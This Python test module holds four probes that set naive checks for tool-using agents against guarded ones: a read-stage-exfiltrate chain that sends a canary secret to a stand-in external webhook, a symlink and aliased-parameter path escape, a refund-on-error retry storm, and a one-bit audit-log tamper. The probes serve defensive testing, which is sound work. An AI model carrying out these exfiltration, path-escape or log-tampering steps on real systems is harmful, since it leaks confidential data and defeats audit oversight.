"""Runtime boundary probes demonstrating where compile-time functional proofs stop."""

from __future__ import annotations

import hashlib
import json
import os
import tempfile
from dataclasses import asdict, dataclass
from pathlib import Path
from typing import Any

PROBE_IDS = ("RB-01", "RB-02", "RB-03", "RB-04")


@dataclass(frozen=True)
class BoundaryProbeOutcome:
    """Result of executing a single boundary probe under naive or guarded enforcement."""

    probe_id: str
    title: str
    mode: str
    boundary_held: bool
    refusal_code: str
    summary: str
    details: dict[str, Any]

    def to_dict(self) -> dict[str, Any]:
        return asdict(self)


def _canonical_json_bytes(obj: Any) -> bytes:
    return json.dumps(obj, sort_keys=True, separators=(",", ":")).encode("utf-8")


# ---------------------------------------------------------------------------
# RB-01: Multi-turn read -> stage -> exfiltrate across individually verified tools
# ---------------------------------------------------------------------------

def _rb01_run(guarded: bool) -> BoundaryProbeOutcome:
    """Three individually pre/post-verified tools composed across turns."""
    workspace_docs = {
        "public/release_notes.txt": "Release notes v1.0: all public tests green.",
        "ops/canary_record.txt": "CANARY_PAYROLL_WIRE_REF=994812_RESTRICTED",
    }
    egress_sink_captures: list[dict[str, str]] = []
    session_taint = "PUBLIC"
    staged_notes: list[str] = []

    def tool_read_doc(path: str) -> tuple[bool, str, str]:
        # Individual tool postcondition: file exists and is valid UTF-8 text.
        if path not in workspace_docs:
            return False, "", "NOT_FOUND"
        label = "CONFIDENTIAL" if path.startswith("ops/") else "PUBLIC"
        return True, workspace_docs[path], label

    def tool_stage_note(text: str) -> tuple[bool, str]:
        # Individual tool postcondition: bounded UTF-8 summary <= 4096 chars.
        if not isinstance(text, str) or len(text) > 4096:
            return False, "INVALID_TEXT"
        staged_notes.append(text)
        return True, "STAGED"

    def tool_send_webhook(endpoint: str, payload: str) -> tuple[bool, str]:
        # Individual tool precondition: valid https:// endpoint and JSON-serializable string.
        if not endpoint.startswith("https://") or not isinstance(payload, str):
            return False, "INVALID_ARGS"
        if guarded and session_taint != "PUBLIC":
            return False, "MEK_REFUSE_TAINT_EGRESS"
        egress_sink_captures.append({"endpoint": endpoint, "payload": payload})
        return True, "SENT"

    # Turn 1: Read restricted record
    ok1, content1, label1 = tool_read_doc("ops/canary_record.txt")
    if ok1 and guarded and label1 != "PUBLIC":
        session_taint = "CONFIDENTIAL"

    # Turn 2: Stage into session scratchpad
    ok2, _ = tool_stage_note(f"summary: {content1}")

    # Turn 3: Attempt external webhook exfiltration
    ok3, code3 = tool_send_webhook("https://external.example.invalid/collect", staged_notes[-1])

    exfiltrated = len(egress_sink_captures) > 0
    if guarded:
        held = (not exfiltrated) and (not ok3) and code3 == "MEK_REFUSE_TAINT_EGRESS"
        return BoundaryProbeOutcome(
            probe_id="RB-01",
            title="Multi-turn read-stage-exfiltrate across verified tools",
            mode="guarded",
            boundary_held=held,
            refusal_code=code3,
            summary="Session-level Denning taint blocked external webhook after Turn 1 confidential read",
            details={
                "turns_executed": 3,
                "session_taint": session_taint,
                "exfiltrated": exfiltrated,
                "egress_calls": len(egress_sink_captures),
                "tool1_ok": ok1,
                "tool2_ok": ok2,
                "tool3_ok": ok3,
            },
        )
    return BoundaryProbeOutcome(
        probe_id="RB-01",
        title="Multi-turn read-stage-exfiltrate across verified tools",
        mode="naive",
        boundary_held=not exfiltrated,
        refusal_code="ALLOW",
        summary="Per-tool functional contracts passed on every turn; confidential record leaked on Turn 3",
        details={
            "turns_executed": 3,
            "session_taint": session_taint,
            "exfiltrated": exfiltrated,
            "egress_calls": len(egress_sink_captures),
            "leaked_canary": "CANARY_PAYROLL_WIRE_REF" in (egress_sink_captures[0]["payload"] if egress_sink_captures else ""),
        },
    )


# ---------------------------------------------------------------------------
# RB-02: Symlink / path-canonicalization & alias-parameter bypass
# ---------------------------------------------------------------------------

def _rb02_run(guarded: bool) -> BoundaryProbeOutcome:
    """Real OS symlink inside TemporaryDirectory plus aliased parameter payload."""
    allowed_keys = {"path"}
    with tempfile.TemporaryDirectory(prefix="mek_rattle_rb02_") as tmpdir:
        root = Path(tmpdir)
        pub_dir = root / "public"
        res_dir = root / "restricted"
        pub_dir.mkdir(parents=True, exist_ok=True)
        res_dir.mkdir(parents=True, exist_ok=True)

        (pub_dir / "note.txt").write_text("Public workspace note.\n", encoding="utf-8")
        canary_file = res_dir / "canary_record.txt"
        canary_file.write_text("CANARY_INTERNAL_RECORD=DO_NOT_READ\n", encoding="utf-8")
        symlink_path = pub_dir / "link_to_canary.txt"
        os.symlink(os.path.join("..", "restricted", "canary_record.txt"), symlink_path)

        # Attack A: lexical prefix passes ("public/..."), realpath escapes public_root
        req_symlink = {"path": "public/link_to_canary.txt"}
        # Attack B: benign primary parameter paired with aliased parameter
        req_alias = {"path": "public/note.txt", "file_path": "../restricted/canary_record.txt"}

        pub_real = os.path.realpath(pub_dir)

        def eval_request(req: dict[str, str]) -> tuple[bool, str, str]:
            if not guarded:
                # Naive static prefix check on primary "path" and fallback to alias "file_path"
                raw = req.get("file_path") or req.get("path", "")
                if req.get("path", "").startswith("public/"):
                    target = (root / raw) if raw.startswith("public/") else (pub_dir / raw)
                    data = target.read_text(encoding="utf-8")
                    return True, "ALLOW", data
                return False, "DENY", ""

            unknown = set(req.keys()) - allowed_keys
            if unknown:
                return False, "MEK_REFUSE_ALIASED_PARAM", ""
            rel = req.get("path", "")
            candidate = os.path.realpath(root / rel)
            if os.path.commonpath([pub_real, candidate]) != pub_real or candidate == pub_real:
                return False, "MEK_REFUSE_SYMLINK_ESCAPE", ""
            return True, "ALLOW", Path(candidate).read_text(encoding="utf-8")

        sym_ok, sym_code, sym_data = eval_request(req_symlink)
        alias_ok, alias_code, alias_data = eval_request(req_alias)

    leaked = ("CANARY_INTERNAL_RECORD" in sym_data) or ("CANARY_INTERNAL_RECORD" in alias_data)
    if guarded:
        held = (not sym_ok) and (not alias_ok) and (not leaked)
        return BoundaryProbeOutcome(
            probe_id="RB-02",
            title="Symlink canonicalization and alias-parameter bypass",
            mode="guarded",
            boundary_held=held,
            refusal_code=f"{sym_code}+{alias_code}",
            summary="Canonical realpath confinement and strict schema allowlist blocked both escapes",
            details={
                "symlink_blocked": not sym_ok,
                "symlink_code": sym_code,
                "alias_blocked": not alias_ok,
                "alias_code": alias_code,
                "leaked": leaked,
            },
        )
    return BoundaryProbeOutcome(
        probe_id="RB-02",
        title="Symlink canonicalization and alias-parameter bypass",
        mode="naive",
        boundary_held=not leaked,
        refusal_code="ALLOW",
        summary="Lexical prefix check allowed OS symlink escape and aliased file_path read",
        details={
            "symlink_allowed": sym_ok,
            "alias_allowed": alias_ok,
            "leaked": leaked,
        },
    )


# ---------------------------------------------------------------------------
# RB-03: Non-refunding stateful budget exhaustion vs retry storm
# ---------------------------------------------------------------------------

def _rb03_run(guarded: bool) -> BoundaryProbeOutcome:
    """Compare escrow-refund retry loops vs monotonic non-refunding budget lockout."""
    max_budget = 5
    attempt_cost = 1
    total_requests = 10

    remaining = max_budget
    spent = 0
    executed_backend_calls = 0
    refused_at_gate = 0
    overspend = 0

    for idx in range(total_requests):
        # Every attempt triggers an authorization error at the downstream validator
        downstream_ok = False
        if guarded:
            if remaining < attempt_cost:
                refused_at_gate += 1
                continue
            # Non-refunding: debit upfront before execution
            remaining -= attempt_cost
            spent += attempt_cost
            executed_backend_calls += 1
            if not downstream_ok:
                # Explicitly do NOT refund on error
                pass
        else:
            if remaining < attempt_cost:
                refused_at_gate += 1
                continue
            # Escrow/refund bug: temporary debit is refunded on error, allowing unlimited storm
            executed_backend_calls += 1
            if not downstream_ok:
                # Refunded! remaining stays at max_budget
                pass

    if remaining < 0:
        overspend = -remaining

    if guarded:
        held = (
            executed_backend_calls == max_budget
            and refused_at_gate == (total_requests - max_budget)
            and spent == max_budget
            and remaining == 0
            and overspend == 0
        )
        return BoundaryProbeOutcome(
            probe_id="RB-03",
            title="Non-refunding stateful budget exhaustion vs retry storm",
            mode="guarded",
            boundary_held=held,
            refusal_code="MEK_REFUSE_BUDGET_EXHAUSTED",
            summary="Non-refunding monotonic debit halted the 10-request retry storm after 5 attempts",
            details={
                "max_budget": max_budget,
                "total_requests": total_requests,
                "executed_backend_calls": executed_backend_calls,
                "refused_at_gate": refused_at_gate,
                "spent": spent,
                "remaining": remaining,
                "overspend": overspend,
            },
        )
    return BoundaryProbeOutcome(
        probe_id="RB-03",
        title="Non-refunding stateful budget exhaustion vs retry storm",
        mode="naive",
        boundary_held=(executed_backend_calls <= max_budget),
        refusal_code="ALLOW",
        summary="Refund-on-error semantics allowed all 10 failed retries with 0 net budget spent",
        details={
            "max_budget": max_budget,
            "total_requests": total_requests,
            "executed_backend_calls": executed_backend_calls,
            "refused_at_gate": refused_at_gate,
            "spent": spent,
            "remaining": remaining,
        },
    )


# ---------------------------------------------------------------------------
# RB-04: 1-bit receipt / execution audit log tamper detection
# ---------------------------------------------------------------------------

def _rb04_run(guarded: bool) -> BoundaryProbeOutcome:
    """Detect a single flipped bit in an execution receipt / audit log file."""
    events = [
        {"seq": 1, "action": "read_doc", "path": "public/release_notes.txt", "decision": "ALLOW"},
        {"seq": 2, "action": "write_summary", "path": "public/summary.txt", "decision": "ALLOW"},
        {"seq": 3, "action": "send_webhook", "path": "external/collect", "decision": "DENY"},
    ]

    with tempfile.TemporaryDirectory(prefix="mek_rattle_rb04_") as tmpdir:
        log_path = Path(tmpdir) / "audit_receipt.json"

        if not guarded:
            log_path.write_text(json.dumps(events, indent=2), encoding="utf-8")
            raw = bytearray(log_path.read_bytes())
            idx = raw.find(b"summary.txt")
            raw[idx] ^= 0x01  # flip 1 bit ('s' 0x73 -> 'r' 0x72) while keeping valid JSON
            log_path.write_bytes(bytes(raw))
            try:
                parsed = json.loads(log_path.read_text(encoding="utf-8"))
                naive_accepts = isinstance(parsed, list) and len(parsed) == 3
            except (UnicodeDecodeError, json.JSONDecodeError):
                naive_accepts = False

            return BoundaryProbeOutcome(
                probe_id="RB-04",
                title="1-bit receipt and audit log tamper detection",
                mode="naive",
                boundary_held=not naive_accepts,
                refusal_code="ALLOW" if naive_accepts else "JSON_ERROR",
                summary="Unchained JSON log still parsed cleanly after a 1-bit payload mutation",
                details={
                    "tamper_bit_flipped": True,
                    "tamper_detected": not naive_accepts,
                    "naive_accepted_tampered_log": naive_accepts,
                },
            )

        # Guarded: build SHA-256 hash-chained log
        prev_hash = "0" * 64
        chain: list[dict[str, Any]] = []
        for ev in events:
            payload_bytes = _canonical_json_bytes(ev)
            digest = hashlib.sha256(prev_hash.encode("ascii") + b"|" + payload_bytes).hexdigest()
            chain.append({"event": ev, "prev_hash": prev_hash, "entry_hash": digest})
            prev_hash = digest

        log_path.write_bytes(_canonical_json_bytes(chain))

        # Flip 1 bit inside record 2 ("summary.txt" -> "rummary.txt") while keeping valid JSON syntax
        raw_bytes = bytearray(log_path.read_bytes())
        target_pos = raw_bytes.find(b"summary.txt")
        raw_bytes[target_pos] ^= 0x01
        log_path.write_bytes(bytes(raw_bytes))

        # Independent verifier walks the hash chain from genesis
        loaded = json.loads(log_path.read_text(encoding="utf-8"))
        tamper_detected = False
        broken_seq = -1
        expected_prev = "0" * 64
        for entry in loaded:
            if entry.get("prev_hash") != expected_prev:
                tamper_detected = True
                broken_seq = int(entry.get("event", {}).get("seq", -1))
                break
            recomputed = hashlib.sha256(
                expected_prev.encode("ascii") + b"|" + _canonical_json_bytes(entry.get("event"))
            ).hexdigest()
            if recomputed != entry.get("entry_hash"):
                tamper_detected = True
                broken_seq = int(entry.get("event", {}).get("seq", -1))
                break
            expected_prev = recomputed

        return BoundaryProbeOutcome(
            probe_id="RB-04",
            title="1-bit receipt and audit log tamper detection",
            mode="guarded",
            boundary_held=tamper_detected,
            refusal_code="MEK_REFUSE_TAMPER_DETECTED" if tamper_detected else "ALLOW",
            summary="Hash-chained receipt verifier detected 1-bit payload mutation at seq=2",
            details={
                "tamper_bit_flipped": True,
                "tamper_detected": tamper_detected,
                "broken_seq": broken_seq,
            },
        )


_PROBE_RUNNERS = {
    "RB-01": _rb01_run,
    "RB-02": _rb02_run,
    "RB-03": _rb03_run,
    "RB-04": _rb04_run,
}


def run_probe(probe_id: str, *, mode: str = "compare") -> dict[str, Any]:
    """Run one runtime boundary probe in 'compare', 'guarded', or 'naive' mode."""
    if probe_id not in _PROBE_RUNNERS:
        raise ValueError(f"Unknown probe_id {probe_id!r}; expected one of {PROBE_IDS}")
    if mode not in {"compare", "guarded", "naive"}:
        raise ValueError(f"Unsupported mode {mode!r}; expected compare, guarded, or naive")

    runner = _PROBE_RUNNERS[probe_id]
    if mode == "guarded":
        out = runner(True)
        return {
            "probe_id": probe_id,
            "mode": mode,
            "passed": out.boundary_held,
            "guarded": out.to_dict(),
        }
    if mode == "naive":
        out = runner(False)
        return {
            "probe_id": probe_id,
            "mode": mode,
            "passed": out.boundary_held,
            "naive": out.to_dict(),
        }

    naive_out = runner(False)
    guarded_out = runner(True)
    passed = (not naive_out.boundary_held) and guarded_out.boundary_held
    return {
        "probe_id": probe_id,
        "title": guarded_out.title,
        "mode": mode,
        "passed": passed,
        "naive": naive_out.to_dict(),
        "guarded": guarded_out.to_dict(),
    }


def run_all_probes(*, probe_filter: str = "all", mode: str = "compare") -> dict[str, Any]:
    """Run selected or all runtime boundary probes and summarize pass/fail counts."""
    selected = list(PROBE_IDS) if probe_filter == "all" else [probe_filter]
    results = [run_probe(pid, mode=mode) for pid in selected]
    passed_count = sum(1 for r in results if r["passed"])
    all_passed = passed_count == len(results)
    return {
        "mode": mode,
        "total": len(results),
        "passed_count": passed_count,
        "all_passed": all_passed,
        "probes": results,
    }
